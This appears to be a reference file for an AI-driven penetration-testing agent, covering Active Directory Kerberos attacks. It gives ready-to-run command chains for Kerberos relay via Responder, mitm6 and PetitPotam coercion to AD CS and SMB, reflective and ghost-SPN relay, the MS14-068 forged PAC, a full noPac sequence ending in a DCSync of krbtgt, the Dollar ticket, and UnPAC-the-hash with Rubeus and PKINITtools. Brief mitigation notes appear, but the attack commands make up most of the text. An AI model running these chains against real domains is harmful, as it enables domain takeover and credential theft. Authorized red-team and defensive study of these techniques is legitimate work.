# AD Kerberos — Relay, Coercion, PAC Bugs & UnPAC-the-Hash

## Kerberos Relay & Coercion

Kerberos relay needs the target service to skip signing/encryption on the `AP-REQ` exchange
(same constraint NTLM relay has), and the relayed `AP-REQ` can only go to a service running
under the identity the client actually requested — so it always pairs with a coercion or
poisoning primitive that gets the victim to build an `AP-REQ` for a target you choose.

krbrelayx, Responder and mitm6 are operator setup (`references/relay-lateral-movement.md`
§ Listener Ports) — hand back their exact lines (exec forms below). The worker-side steps (the
dnstool record, the PetitPotam trigger) run once the listener is up.

**Over HTTP** (LLMNR/multicast poisoning) — an HTTP client fails to
resolve a hostname, Responder answers with a spoofed *answer name*
pointing at an arbitrary relay target, the victim requests an ST for that
target and sends the `AP-REQ` to the attacker's web server:
```bash
/opt/tools/Responder/venv/bin/python3 /opt/tools/Responder/Responder.py -I eth0 -N $RELAY_TARGET_NETBIOS          # operator-run
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/krbrelayx.py --target "http://$ADCS_HOST/certsrv/" -ip $ATTACKER_IP --adcs --template User   # operator-run with Responder (references/relay-lateral-movement.md § Listener Ports)
```

**Over DNS** (via mitm6) — abuses DNS Secure Dynamic Update's Kerberos-
authenticated `TKEY` exchange; poisoning IPv6 config gets a client to
Kerberos-authenticate a DNS update, which gets relayed onward (commonly
to AD CS web enrollment — ESC8):
```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/krbrelayx.py --target http://adcs.domain.local/certsrv/ -ip $ATTACKER_IP --victim $TARGET_FQDN --adcs --template Machine   # operator-run with mitm6 (references/relay-lateral-movement.md § Listener Ports)
mitm6 --domain $DOMAIN --host-allowlist $TARGET_FQDN --relay adcs.domain.local -v   # operator-run
```

**Over SMB** — abuses how SMB clients marshal `CREDENTIAL_TARGET_INFORMATION`
into the SPN string; registering a DNS record matching that marshaled
suffix causes the client to build an `AP-REQ` for the *intended* target
but connect to (and hand its ticket to) the attacker's rogue record:
```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r "[NETBIOS]1UWhRC...AAAA" -d $ATTACKER_IP --action add $DC_IP --tcp
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -u user -p pass -d $DOMAIN "[NETBIOS]1UWhRC...AAAA" target.domain.local
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/krbrelayx.py -t "http://$CA/certsrv/certfnsh.asp" --adcs --template DomainController -v $RELAYED_TARGET_SAMNAME   # operator-run (references/relay-lateral-movement.md § Listener Ports)
```

**Reflective relay** (CVE-2025-33073 and the later Unicode-normalization
variant) — relays a machine's Kerberos authentication *back to itself*,
granting local admin, by registering a DNS record that resolves to the
attacker while sidestepping the loopback/self-authentication checks
Windows applies (the coerced name, and the NTLM form: `references/relay-ntlm.md` § NTLM reflection). Requires a
patched `krbrelayx` that strips `MechType`/token-OID negotiation so the target accepts pure Kerberos instead of
falling back to NTLM:
```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p pass $DC_IP -a add -r "target1UWhRC...AAAA" -d $ATTACKER_IP
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/krbrelayx.py -t TARGET.DOMAIN.LOCAL   # operator-run (references/relay-lateral-movement.md § Listener Ports); SMB2 is on by default (only -no-smb2support exists)
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -d $DOMAIN -u user -p pass "TARGET1UWhRC...AAAA" TARGET.DOMAIN.LOCAL
```

**Ghost SPN reflection.** **Assumption:** closing the marshalled-name trick closes Kerberos reflection. A computer
can carry a `HOST/` or `CIFS/` SPN for a name that no longer resolves (a decommissioned alias, an
old load-balancer name). Register that name in DNS pointing at your relay and coerce the computer
to it: it asks for a ticket to `CIFS/<ghost>`, which the KDC encrypts to the computer's own
account, and relaying that AP-REQ to its SMB server logs on as the computer (SYSTEM).

**Signal:** computer objects whose SPN host part has no DNS record. **Test** (read-only):
```bash
ldapsearch -LLL -H ldap://<DC_IP> -x -D '<USER>@<DOMAIN>' -w '<PASS>' -b '<BASE_DN>' \
  -E pr=1000/noprompt '(objectClass=computer)' servicePrincipalName   # then resolve each HOST/ and CIFS/ host name (dig)
```
Rights: any domain user (domain users may create DNS records by default). Registering the name and
coercing are `state-change`; the record is a fixture to remove. **Proof:** an AP-REQ for the ghost
name arriving from the computer itself, then SYSTEM. **Not it:** NTLM is not concerned; `HTTP/` or
`MSSQLSvc/` SPNs need that service answering; SMB signing on the target stops it unless the host
also predates the re-authentication fix (`references/relay-ntlm.md` § Re-authentication). Fixed in
October 2025.

Kerberos AP-REQ relay is channel-sensitive: relaying to LDAP/LDAPS is effectively dead in the
HTTP-coercion case (those coercions request signed `TKEY`/`Negotiate` exchanges), so the viable
Kerberos-relay targets are AD CS HTTP(S) enrollment (ESC8), SMB (unsigned, or signed on a host
without the same-user check, `references/relay-ntlm.md` § Re-authentication), and SCCM/MSSQL
endpoints without channel binding. (NTLM relay to LDAP(S) is a different calculus — the mitm6 +
LDAPS RBCD chain (`references/relay-ntlm.md`) and relay-to-LDAPS Shadow Credentials (`skill_ref('adcs-methodology', 'adcs-shadow-credentials')`)
work where signing/channel binding aren't enforced, and a DC without the October 2026 update can be
relayed to on 389 even where both are.) The coercion catalog lives in
`references/relay-lateral-movement.md`.

## PAC Validation, Principal-Confusion Bugs & UnPAC-the-Hash

### Forged-PAC Signature Bypass

An unpatched KDC accepted PAC "signatures" as short as a non-keyed hash (e.g. MD5) — a PAC
claiming Domain Admins membership could be forged without the `krbtgt` key. The
instance is **MS14-068** (CVE-2014-6324, patched Nov 2014) — dead against patched
DCs; check patch level (`KB3011780`) before spending time on it.

```bash
# Get the target user's SID (rpcclient/PowerView/netexec all work; WMIC is removed/optional on Win11 24H2+/Server 2025)
rpcclient -c "lookupnames john.smith" $DC_IP

# Forge and request the privileged TGT (pykek, generalized MS14-068 exploit)
python2 /opt/tools/pykek/ms14-068.py -u user@domain.local -s $USER_SID -d $DC_FQDN -p $PASSWORD

# Load and confirm privilege (e.g. via DCSync)
mimikatz.exe "kerberos::ptc TGT_user@domain.local.ccache"
```
*Mitigation*: patch (KB3011780).

### sAMAccountName Spoofing / Missing-PAC DC Impersonation

During S4U2self, if the requested principal isn't found the KDC retries with a trailing `$`.
Combined with computer-account create/rename (`MachineAccountQuota` > 0): rename a controlled
machine account to a DC's name minus the `$`, obtain a TGT under it, rename back — the KDC's
fallback then resolves the stale TGT's principal to the real DC, and S4U2self yields an ST
impersonating any user against the DC. (**NoPac**/**sam-the-admin**, CVE-2021-42278 +
CVE-2021-42287, patched Nov 2021.)

```bash
# 1. Create a computer account (MachineAccountQuota abuse)
addcomputer.py -computer-name 'Ctrl$' -computer-pass 'Passw0rd!' -dc-host $DC 'domain.local/user:pass'
# 2. Clear its SPNs, then rename it to the DC's name without the trailing $
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/addspn.py -u 'domain\user' -p pass -t 'Ctrl$' --clear $DC
renameMachine.py -current-name 'Ctrl$' -new-name 'DC01' -dc-ip $DC 'domain.local/user:pass'
# 3. Request a TGT under that name
getTGT.py -dc-ip $DC 'domain.local/DC01:Passw0rd!'
# 4. Rename back
renameMachine.py -current-name 'DC01' -new-name 'Ctrl$' 'domain.local/user:pass'
# 5. S4U2self to impersonate any user, presenting the stale TGT — KDC's $ fallback resolves it to the real DC
KRB5CCNAME=DC01.ccache getST.py -self -impersonate Administrator -spn cifs/DC01.domain.local -k -no-pass -dc-ip $DC 'domain.local/DC01'
# 6. DCSync
KRB5CCNAME=Administrator.ccache secretsdump.py -just-dc-user krbtgt -k -no-pass -dc-ip $DC @DC01.domain.local
```
Automated: `noPac.exe`/`noPac.py` (in the image as
`/opt/tools/noPac/venv/bin/python3 /opt/tools/noPac/noPac.py`), `sam_the_admin.py`,
[Pachine](https://github.com/ly4k/Pachine) (both not in the image: operator-provisioned). Check
exposure first with `netexec smb $DC_IP -u '' -p '' -d domain -M nopac` and
`netexec ldap $DC_IP -u user -p pass -M maq`.

**Dollar ticket** — same `$`-name-confusion root cause and same
`MachineAccountQuota` prerequisite, aimed at MIT-Kerberos/SSSD-joined
Linux hosts instead of a DC: create a computer account named after a
privileged local account (e.g. `root$`), request a TGT for the bare name
`root`, and an SSSD/`auth_to_local`-mapped SSH service strips the
trailing `$` and grants local root. Check whenever Linux hosts are
domain-joined.

*Mitigation for both*: patch (KB5007247/KB5008601/KB5008602/KB5007205 +
KB5008102/KB5008380); set `MachineAccountQuota` to `0` where computer
self-service account creation isn't needed; for domain-joined Linux,
enable SSSD `pac_check` and disable the `an2ln` localauth plugin.

## UnPAC-the-Hash

If PKINIT (certificate-based) pre-authentication is available for an
account — via a legitimately issued cert, or via a Shadow Credentials /
golden-certificate primitive covered in `skill_ref('adcs-methodology', 'adcs-shadow-credentials')` / `skill_ref('adcs-methodology', 'adcs-relay-forgery')`
— the TGT's PAC contains a `PAC_CREDENTIAL_INFO` structure with the
account's actual NTLM hash, recoverable by combining S4U2self with U2U:

```bash
/opt/tools/PKINITtools/venv/bin/python3 /opt/tools/PKINITtools/gettgtpkinit.py -cert-pfx cert.pfx -pfx-pass "$PFX_PASS" "$DOMAIN/$TARGET" tgt.ccache
export KRB5CCNAME=tgt.ccache
/opt/tools/PKINITtools/venv/bin/python3 /opt/tools/PKINITtools/getnthash.py -key "$SESSION_KEY" "$DOMAIN/$TARGET"

# Windows
Rubeus.exe asktgt /getcredentials /user:"$TARGET" /certificate:"$B64_CERT" /password:"$CERT_PASSWORD" /domain:"$DOMAIN" /dc:$DC /show
```
The resulting NT hash feeds directly into overpass-the-hash, delegation
abuse (`references/kerberos-delegation.md`), or credential-access tooling. To obtain
the certificate/private key, see
`skill_ref('adcs-methodology', 'adcs-shadow-credentials')` for Shadow Credentials, `skill_ref('adcs-methodology', 'adcs-relay-forgery')` for certificate
template abuse.

## Next steps

- Finding roastable/delegation/PAC-bug-exposed accounts → `references/recon.md`
- Coercion primitives (PrinterBug/PetitPotam/ShadowCoerce) → `references/relay-lateral-movement.md`; PrivExchange → `references/relay-host-to-host.md` § Exchange-based coercion
- ESC8 relay targets + cert material for UnPAC-the-hash/PKINIT → `skill_ref('adcs-methodology', 'adcs-relay-forgery')`
- Broader credential dumping → `references/credential-access-ntds.md`, `references/credential-access-dpapi-lsass.md`; Shadow Credentials → `skill_ref('adcs-methodology', 'adcs-shadow-credentials')`
- Cross-domain/forest delegation & trust abuse → `references/trusts-pam-federation.md`, `references/trusts.md`
- Turning a captured/forged ticket into standing access: golden/silver/diamond/sapphire → `references/persistence-tickets.md`; DCShadow → `references/persistence.md`; skeleton key → `references/persistence-skeleton-sid.md`
